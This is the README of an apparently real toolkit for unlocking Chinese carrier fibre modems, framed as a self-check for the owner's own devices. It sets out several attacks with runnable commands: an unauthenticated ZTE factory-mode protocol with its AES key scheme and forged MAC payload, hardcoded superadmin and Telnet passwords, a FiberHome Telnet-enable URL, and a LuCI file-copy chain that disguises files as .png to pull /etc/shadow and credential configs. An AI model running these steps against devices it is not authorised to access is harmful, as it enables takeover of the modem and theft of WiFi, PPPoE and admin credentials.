# ontkit

多厂商光猫（ONT）安全自查工具：识别固件家族 → 开启 Telnet → 读取配置 → 提取凭据。

## 型号对照

| 型号 | 厂商 | 固件家族 | 默认端口 | 主要入口 | 状态 |
|---|---|---|---|---|---|
| 九联 UNG853H | 九联（移动定制） | ZTE 系 | 80 | `.gch` + `lastgood.xml` | 推断，待真机验证 |
| 吉比特 H3-2 | 吉比特 | ZTE 系 | 80 | `.gch` + `sendcmd` | 推断，待真机验证 |
| 中兴 ZXHN G7615 | 中兴 | ZTE 系 | 8080 | `webFac` 工厂模式 | 协议已按公开实现移植 |
| 烽火 HG6042A1 | 烽火 | FiberHome | 8080 | `telnetenable.cgi?key=<MAC>` | 有公开案例，未复现 |
| 华为 HS8145X6 | 华为 | 华为 ssmp | 80 | Web 登录 → 开 Telnet | 实验性 |
| 华为 B866-L1 | 华为 | 华为 ssmp | 80 | 同上 | 实验性 |
| 中兴 ZXHN F450 | 中兴（天翼网关） | **ZTE LuCI 分支** | 80（门户 8080） | `/cgi-bin/luci/admin/storage/` 三接口外带 | ✅ 本人真机验证 |

> 判断依据：UNG853H 的超级密码社区方法围绕 `lastgood.xml` 展开，`sidbg`/`sendcmd`/`webFac` 是中兴方案的标志性组件；G7615 直接命中 zteOnu 的支持列表；HS8145X6 / B866-L1 为华为 ssmp 体系，登录与 Telnet 机制与中兴完全不同，因此单列一套引擎。

## 快速开始

```bash
# 1) 先识别
python3 -m ontkit probe -H 192.168.1.1

# 2) 中兴系：开 Telnet + 提凭据
python3 -m ontkit zte -H 192.168.1.1 -p 8080 --mode factory --enable-telnet

# 3) 华为系
python3 -m ontkit huawei -H 192.168.1.1
```

按型号直接跑（入口脚本会自动补默认端口）：

```bash
python3 models/ung853h.py  -H 192.168.1.1 -u user -P '背面贴纸密码' --extract
python3 models/h3_2.py     -H 192.168.1.1 -u user -P '背面贴纸密码' --extract
python3 models/g7615.py    -H 192.168.1.1 --mode factory --enable-telnet
python3 models/hs8145x6.py -H 192.168.1.1
python3 models/b866l1.py   -H 192.168.1.1
```

## 中兴系原理

### 1. webFac 工厂模式

设备在 `http://<ip>:8080` 暴露一个未鉴权的 `webFac` 接口，流程为：

```
POST webFac      SendSq.gch                 复位，返回 400 表示就绪
POST webFac      RequestFactoryMode.gch     申请进入工厂模式
POST webFac      SendSq.gch?rand=<当前秒>    握手，返回版本与随机数
POST webFacEntry AES(CheckLoginAuth.gch?user=telecomadmin&pass=nE7jA%5m)
POST webFacEntry AES(FactoryMode.gch?mode=2) 返回 telnet 账号密码
```

- 密钥由 96 字节密钥池按 `rand`（及 `newrand`）切片后异或 `0xA5` 得到 24 字节
- 通信体为 **AES-ECB + 零填充**
- 版本 2 的设备还要求先发 `SendInfo.gch`，其 payload 把本机 MAC 编码成 46 字节

### 2. SendInfo 的数学

设备侧校验：把 payload 每 4 字节读成小端整数 `w`，计算 `w^1271 mod 2537`，取低 8 位；每 6 个结果与客户端 MAC 比对。

因此本工具反解：对每个 MAC 字节找 `v` 使 `(v^1271 mod 2537) & 0xff` 等于它，填入 payload。`magic_bytes()` 生成后可用 `verify_payload()` 自测（已在本地验证通过）。

### 3. 配置读取

```bash
sendcmd 1 DB set TelnetCfg 0 Lan_Enable 1
sendcmd 1 DB set TelnetCfg 0 TSLan_UName root
sendcmd 1 DB set TelnetCfg 0 TSLan_UPwd  Zte521
sendcmd 1 DB set TelnetCfg 0 Max_Con_Num 3
sendcmd 1 DB set TelnetCfg 0 InitSecLvl 3
sendcmd 1 DB save
sidbg 1 DB decry /userconfig/cfg/db_user_cfg.xml
```

解出的明文配置包含 `DevAuthInfo`（Web 账号）、`TelnetUser`、`WANCPPP`（PPPoE）、`WLANPSK`（WiFi 密钥）。

## 华为系原理（实验性）

- 默认超管：电信 `telecomadmin/nE7jA%5m`，移动 `CMCCAdmin/aDm8H%MdA`
- Telnet：`root/adminHW`，进入后常需 `su`
- 开启入口各固件不同，工具会依次尝试 `/onttelnet.cgi`、`/enableTelnet.cgi` 等，失败则提示在 Web「安全 → 设备访问控制」手动开启

华为的 `su` 密码由设备序列号推导，各版本算法不一，本工具**未内置**该算法，避免给出不可靠结果。

## 中兴 LuCI 分支流程（F450 等天翼网关）

管理面不是 `.gch`，也没有 `webFac`，`telnet.gch` 与 23 端口一律不可用；靠 LuCI 存储模块的三个
接口把文件"搬"到 Web 根目录再下载。

```bash
python3 -m ontkit luci -H 192.168.1.1 -u useradmin -P '贴纸密码' --docroot
python3 -m ontkit luci -H 192.168.1.1 -u useradmin -P '贴纸密码' --cat /etc/shadow --no-decode
python3 -m ontkit luci -H 192.168.1.1 -u useradmin -P '贴纸密码' --extract
```

链路：`openFolder` 列目录 → `copyMove` 复制到 docroot → `rename` 改 `.png` 绕过后缀白名单 →
`GET` 下载 → `deleteFiles` 复原。三个要点：

- `rename`/`copyMove` 对不存在的目标目录**静默丢弃**且仍返回成功，所以成功判据只能是 `GET` 200 且字节非 0
- `token` 必须从 storage 页面实时提取，过期值一律 403
- 配置包 `db_user_cfg.xml` **不是加密**，是「72 字节头 + 分块 zlib」：`0x04` 处明文总长、`0x48` 起 `78 da`，用 `decode_cfg()` 逐段解压，**不要**去试 `zte_factory` 的密钥池

## 已知限制

- 除 G7615 的 webFac 协议外，其余型号均**未经真机验证**，请把运行日志反馈后再迭代
- 光猫升级固件后接口路径可能变化
- 部分运营商固件把 webFac 关闭，此时工厂模式不可用
- 华为系目前只能做「登录 + 尝试开启 Telnet」，不保证成功

## 免责声明

仅限对你**自有设备**进行维护与自查。未经授权访问他人设备违反法律。

## 安全提醒

- 华为/中兴的 Web 登录都有失败计数（通常 3 次），本工具已把尝试上限设为 3 次并在达到后停止
- 若设备已因多次失败进入延时校验，请静默等待 10~30 分钟再试，不要继续重试
- 首次在真机上运行时建议加 `--mode web` 只做只读探测，确认流程后再开启 `--enable-telnet`

## 烽火（FiberHome）流程

公开实操来源：[阿凡博客 · 烽火光猫 HG6042A1](https://blog.iafan.com/post-6.html)

```bash
python3 -m ontkit fiberhome -H 192.168.1.1 -m AA:BB:CC:DD:EE:FF
```

1. `GET http://<ip>:8080/cgi-bin/telnetenable.cgi?telnetenable=1&key=<MAC大写12位>`
2. Telnet：`admin` / `Fh@<MAC 后六位大写>`
3. `load_cli factory` → `show admin_name` / `show admin_pwd`
4. 需要 su 时：`root` / `hg2x0`（部分固件）

## 其他机型的公开案例

| 机型 | 关键点 | 来源 |
|---|---|---|
| 九联 UNG953h1-S | Telnet 默认 `useradmin/useradmin`；超密在加密的 `lastgood.xml` | [cnblogs](https://www.cnblogs.com/Prego/p/22631311) |
| 移动 GM232 | `telnet.gch` 中 `%` 必须写成 `%25`；Telnet 口令在 `config.bin`（RouterPassView 搜 `TS_UPwd`） | [萝卜头论坛](https://bbs.luobotou.org/forum.php?mod=viewthread&tid=49623) |
